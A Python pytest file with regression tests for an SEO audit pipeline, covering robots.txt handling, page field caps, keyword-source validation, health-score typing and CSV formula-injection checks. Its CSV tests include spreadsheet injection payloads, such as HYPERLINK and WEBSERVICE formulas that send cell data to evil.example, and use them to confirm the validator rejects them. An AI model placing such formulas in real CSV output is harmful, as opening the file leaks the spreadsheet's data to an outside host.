"""Regression tests for the v2.7.1 Stage 0 pipeline fixes (crawl_site, validate_audit_data)."""

from __future__ import annotations

import json
import os
import sys
import time

import pytest

_SCRIPTS = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "scripts")
if _SCRIPTS not in sys.path:
    sys.path.insert(0, _SCRIPTS)

import crawl_site as cs  # noqa: E402
import validate_audit_data as vad  # noqa: E402

HOME_HTML = b"<html><head><title>Home</title></head><body><h1>Home</h1></body></html>"


def _page(url: str, body: bytes = HOME_HTML) -> dict:
    return {"status": 200, "headers": {"Content-Type": "text/html"}, "body": body, "url": url}


def _crawl_with_robots(robots_response) -> tuple[dict, list[str]]:
    fetched: list[str] = []

    def fetcher(url: str) -> dict:
        fetched.append(url)
        if url.endswith("/robots.txt"):
            if isinstance(robots_response, Exception):
                raise robots_response
            return dict(robots_response, url=url)
        return _page(url)

    result = cs.crawl_site("https://example.com/", max_pages=5, include_sitemap=False, fetcher=fetcher)
    return result, fetched


# ---------------------------------------------------------------- 1. robots.txt outcomes

@pytest.mark.parametrize(
    "robots_response",
    [
        {"status": None, "headers": {}, "body": b"", "error": "connection timed out"},
        {"status": 200, "headers": {}, "body": b"User-agent: *\nAllow: /\n", "error": "read deadline exceeded"},
        {"status": 301, "headers": {"Location": "https://other.example.org/robots.txt"}, "body": b""},
        {"status": 301, "headers": {"Location": "/robots.txt"}, "body": b""},
        {"status": 304, "headers": {}, "body": b""},
        RuntimeError("connection refused"),
    ],
    ids=["network-error", "read-deadline", "cross-origin-redirect", "redirect-loop", "odd-status", "raises"],
)
def test_unreachable_robots_txt_means_complete_disallow(robots_response) -> None:
    result, fetched = _crawl_with_robots(robots_response)
    meta = result["meta"]
    assert all(url.endswith("/robots.txt") for url in fetched), fetched
    assert meta["pages_crawled"] == 0
    assert meta["robots_status"] == "unreachable_disallow_all"
    assert meta["robots_error"]
    assert "blocked crawl, not an empty site" in meta["crawl_blocked_reason"]


def test_robots_txt_5xx_is_disclosed_as_server_error_disallow() -> None:
    result, fetched = _crawl_with_robots({"status": 503, "headers": {}, "body": b"down"})
    meta = result["meta"]
    assert fetched == ["https://example.com/robots.txt"]
    assert meta["pages_crawled"] == 0
    assert meta["robots_status"] == "server_error_disallow_all"
    assert meta["robots_http_status"] == 503
    assert "HTTP 503" in meta["crawl_blocked_reason"]


@pytest.mark.parametrize("status", [401, 403, 404, 410])
def test_robots_txt_4xx_stays_allow_all(status: int) -> None:
    result, _ = _crawl_with_robots({"status": status, "headers": {}, "body": b"nope"})
    meta = result["meta"]
    assert meta["pages_crawled"] == 1
    assert meta["robots_status"] == "unavailable_4xx"
    assert meta["robots_http_status"] == status
    assert meta["crawl_blocked_reason"] is None


def test_robots_txt_429_stops_as_rate_limited() -> None:
    result, fetched = _crawl_with_robots({"status": 429, "headers": {"Retry-After": "60"}, "body": b"slow down"})
    meta = result["meta"]
    assert fetched == ["https://example.com/robots.txt"]
    assert meta["pages_crawled"] == 0
    assert meta["robots_http_status"] == 429
    assert meta["crawl_complete"] is False
    assert meta["crawl_blocked_reason"]


def test_robots_txt_ok_is_recorded() -> None:
    result, _ = _crawl_with_robots(
        {"status": 200, "headers": {"Content-Type": "text/plain"}, "body": b"User-agent: *\nAllow: /\n"}
    )
    meta = result["meta"]
    assert meta["pages_crawled"] == 1
    assert (meta["robots_status"], meta["robots_http_status"], meta["robots_error"]) == ("ok", 200, None)
    assert meta["crawl_blocked_reason"] is None


def test_robots_error_text_is_capped() -> None:
    result, _ = _crawl_with_robots({"status": None, "headers": {}, "body": b"", "error": "x" * 50_000})
    assert len(result["meta"]["robots_error"]) == cs.MAX_ROBOTS_ERROR_CHARS
    assert len(json.dumps(result)) < 5_000


def test_cli_text_output_says_the_crawl_was_blocked(monkeypatch: pytest.MonkeyPatch, capsys) -> None:
    real_crawl = cs.crawl_site

    def fetcher(url: str) -> dict:
        return {"status": None, "headers": {}, "body": b"", "url": url, "error": "connection timed out"}

    monkeypatch.setattr(cs, "crawl_site", lambda url, **kw: real_crawl(url, **dict(kw, fetcher=fetcher)))
    monkeypatch.setattr(sys, "argv", ["crawl_site.py", "https://example.com/", "--no-sitemap"])
    assert cs.main() == 0
    out = capsys.readouterr().out
    assert out.startswith("CRAWL BLOCKED: robots.txt could not be read")
    assert "connection timed out" in out
    assert "unreachable_disallow_all" in out


# ---------------------------------------------------------------- 5. page field caps

def test_hostile_page_fields_are_capped_in_the_page_record() -> None:
    title = "T" * 300_000
    desc = "D" * 300_000
    h1s = "".join(f"<h1>{'H' * 5_000} {i}</h1>" for i in range(200))
    html = (
        f'<html><head><title>{title}</title><meta name="description" content="{desc}"></head>'
        f"<body>{h1s}</body></html>"
    ).encode("utf-8")

    def fetcher(url: str) -> dict:
        if url.endswith("/robots.txt"):
            return {"status": 404, "headers": {}, "body": b"", "url": url}
        return _page(url, html)

    result = cs.crawl_site("https://example.com/", max_pages=1, include_sitemap=False, fetcher=fetcher)
    page = result["pages"][0]
    assert len(page["title"]) == cs.MAX_TITLE_CHARS
    assert len(page["meta_description"]) == cs.MAX_DESCRIPTION_CHARS
    assert len(page["h1"]) == cs.MAX_H1_COUNT
    assert all(len(h) <= cs.MAX_H1_CHARS for h in page["h1"])
    # The true sizes stay visible so "title too long" and "multiple H1" findings still work.
    assert page["title_len"] == 300_000
    assert page["desc_len"] == 300_000
    assert page["h1_count"] == 200
    assert page["truncated_fields"] == ["title", "meta_description", "h1"]
    assert len(json.dumps(result)) < 20_000


def test_ordinary_page_fields_are_unchanged_and_not_flagged() -> None:
    def fetcher(url: str) -> dict:
        if url.endswith("/robots.txt"):
            return {"status": 404, "headers": {}, "body": b"", "url": url}
        return _page(url)

    page = cs.crawl_site("https://example.com/", max_pages=1, include_sitemap=False, fetcher=fetcher)["pages"][0]
    assert (page["title"], page["title_len"], page["h1"], page["h1_count"]) == ("Home", 4, ["Home"], 1)
    assert "truncated_fields" not in page


# ---------------------------------------------------------------- 2. keyword sources fail closed

def _kw(source, **fields) -> dict:
    block: dict = {"items": [dict({"keyword": "blue widgets"}, **fields)]}
    if source is not None:
        block["data_source"] = source
    return vad.validate_audit_data({"keyword_opportunities": block})


@pytest.mark.parametrize("source", ["Keyword research", "SERP analysis", "Industry benchmarks", "AI analysis"])
@pytest.mark.parametrize("field", ["search_volume", "difficulty", "position", "current_ranking"])
def test_unknown_keyword_source_cannot_carry_numeric_metrics(source: str, field: str) -> None:
    res = _kw(source, **{field: 1200})
    assert res["status"] == "FAIL"
    assert any("Allowed sources:" in e and "dataforseo" in e and field in e for e in res["errors"]), res["errors"]


def test_unknown_keyword_source_on_the_item_overrides_a_measured_parent() -> None:
    res = vad.validate_audit_data(
        {
            "keyword_opportunities": {
                "data_source": "GSC",
                "items": [{"keyword": "k", "source": "Keyword research", "search_volume": 900}],
            }
        }
    )
    assert res["status"] == "FAIL"


@pytest.mark.parametrize(
    "source",
    ["GSC", "DataForSEO Keyword Overview", "Google Search Console", "GSC (DataForSEO unavailable)", "Keyword Planner"],
)
def test_measured_keyword_sources_still_carry_numeric_metrics(source: str) -> None:
    res = _kw(source, search_volume=1200, difficulty=40, position=7)
    assert res["errors"] == []


@pytest.mark.parametrize(
    "source", ["Keyword research", "SERP analysis", "WebSearch (zero-paid-tool fallback)", None]
)
def test_any_keyword_source_may_carry_null_metrics_but_no_websearch_rank(source) -> None:
    res = _kw(
        source,
        search_volume=None,
        difficulty_score=None,
        current_position=None,
        current_ranking=None,
        est_difficulty="Medium",
    )
    assert res["errors"] == []
    assert _kw(source, current_ranking="Observed #4 (WebSearch)")["status"] == "FAIL"


# ---------------------------------------------------------------- 3. health_score type

@pytest.mark.parametrize("score", ["92", "92/100", "150", " 92 ", "ninety", True, False, [92], {"v": 92}])
def test_health_score_must_be_a_real_number(score) -> None:
    res = vad.validate_audit_data({"summary": {"health_score": score}})
    assert res["status"] == "FAIL"
    assert any("summary.health_score" in e for e in res["errors"]), res["errors"]


def test_string_health_score_no_longer_skips_the_arithmetic_check() -> None:
    res = vad.validate_audit_data(
        {
            "summary": {"health_score": "92"},
            "categories": [{"name": "Technical", "weight": 100, "score": 10}],
        }
    )
    assert res["status"] == "FAIL"


@pytest.mark.parametrize("score", [0, 92, 87.5, 100, None, "N/A"])
def test_numeric_null_and_not_scored_health_scores_pass(score) -> None:
    assert vad.validate_audit_data({"summary": {"health_score": score}})["errors"] == []


# ---------------------------------------------------------------- 4. CSV sign-led formulas

def _csv(cell: str) -> dict:
    escaped = cell.replace('"', '""')
    content = f'url,value\nhttps://example.com/,"{escaped}"\n'
    return vad.validate_audit_data({"fix_kit": {"files": [{"filename": "meta.csv", "content": content}]}})


@pytest.mark.parametrize(
    "cell",
    [
        '-1+HYPERLINK("http://evil.example/?"&A1,"x")',
        '+1*WEBSERVICE("http://evil.example/"&B2)',
        '-1&IMPORTXML("u","x")',
        '-.5+HYPERLINK("u","x")',
        '-1.+HYPERLINK("u","x")',
        '+1e3-HYPERLINK("u","x")',
        '-50%+HYPERLINK("u","x")',
        '-1 + HYPERLINK ("u","x")',
        '-1+-HYPERLINK("u","x")',
        '+1+(HYPERLINK("u","x"))',
        '-1<>WEBSERVICE("u")',
        '-1&"x"',
        "+1+A1",
        "-1+$A$1",
        "-1+Sheet1!A1",
        '-1 WEBSERVICE("u")',
        ' -1+HYPERLINK("u","x")',
    ],
)
def test_sign_led_formulas_that_start_with_a_number_are_rejected(cell: str) -> None:
    assert _csv(cell)["status"] == "FAIL", cell


@pytest.mark.parametrize(
    "cell",
    [
        "-", "- Best Guide", "+15% Faster CI Tool", "-15% bounce rate", "-42", "+25", "-0.5", "-.5",
        "+1e3", "-50% - Black Friday Sale", "+25 SEO Tips (2026 Edition)", "-5 & counting",
        "-20% B2B churn", "+3 - B2B Marketing Guide", "-10 off: summer sale", "@brand | Official Site",
    ],
)
def test_ordinary_sign_led_values_still_pass(cell: str) -> None:
    assert _csv(cell)["errors"] == [], cell


@pytest.mark.parametrize(
    "rest",
    ["1" * 200_000, "1" + "+" * 200_000, "1+" + "(" * 200_000, "1+" + "a" * 200_000, "1 " + "a" * 200_000],
)
def test_sign_led_formula_check_stays_linear_on_hostile_cells(rest: str) -> None:
    started = time.monotonic()
    vad._is_unsafe_csv_formula_cell("-" + rest)
    assert time.monotonic() - started < 5
